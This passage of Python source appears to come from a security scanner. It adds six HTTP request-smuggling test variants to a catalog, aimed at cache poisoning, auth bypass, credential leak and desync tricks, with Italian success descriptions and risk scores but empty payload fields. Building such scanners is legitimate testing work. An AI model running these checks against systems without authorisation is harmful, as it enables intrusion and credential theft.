        v("Request smuggling to cache poisoning", "POST", "{target}{endpoint}", "diff_between_requests", "la risposta cachata contiene il payload smuggled", "", "Smuggling verso cache poisoning.", post="cache_poisoning", post_detail="cache_poisoning_via_smuggling", risk=5, conf=3),
        v("Request smuggling to auth bypass", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta smuggled bypassa l'autenticazione", "", "Smuggling verso auth bypass.", risk=5, conf=3),
        v("Request smuggling to credential leak", "POST", "{target}{endpoint}", "diff_between_requests", "la richiesta smuggled estrae credenziali", "", "Smuggling verso credential leak.", post="credential_leak", post_detail="credentials_via_smuggling", risk=5, conf=3),
        v("Request smuggling via chunked encoding", "POST", "{target}{endpoint}", "diff_between_requests", "il chunked encoding produce desync", "", "Smuggling via chunked.", risk=5, conf=3),
        v("Request smuggling via transfer-encoding obfuscation", "POST", "{target}{endpoint}", "diff_between_requests", "l'obfuscation di Transfer-Encoding produce desync", "", "Smuggling via obfuscation.", risk=5, conf=3),
        v("Request smuggling via content-length conflict", "POST", "{target}{endpoint}", "diff_between_requests", "il conflitto CL produce desync", "", "Smuggling via conflitto CL.", risk=5, conf=3),
    ],
}

for _k, _vs in WAVE2.items():
    if _k in CATALOG:
        CATALOG[_k]["variants"].extend(_vs)
    else:
        CATALOG[_k] = {"post": "rce", "family": _k, "tags": [_k], "pp": {}, "variants": _vs}

if __name__ == "__main__":
    raise SystemExit(main())
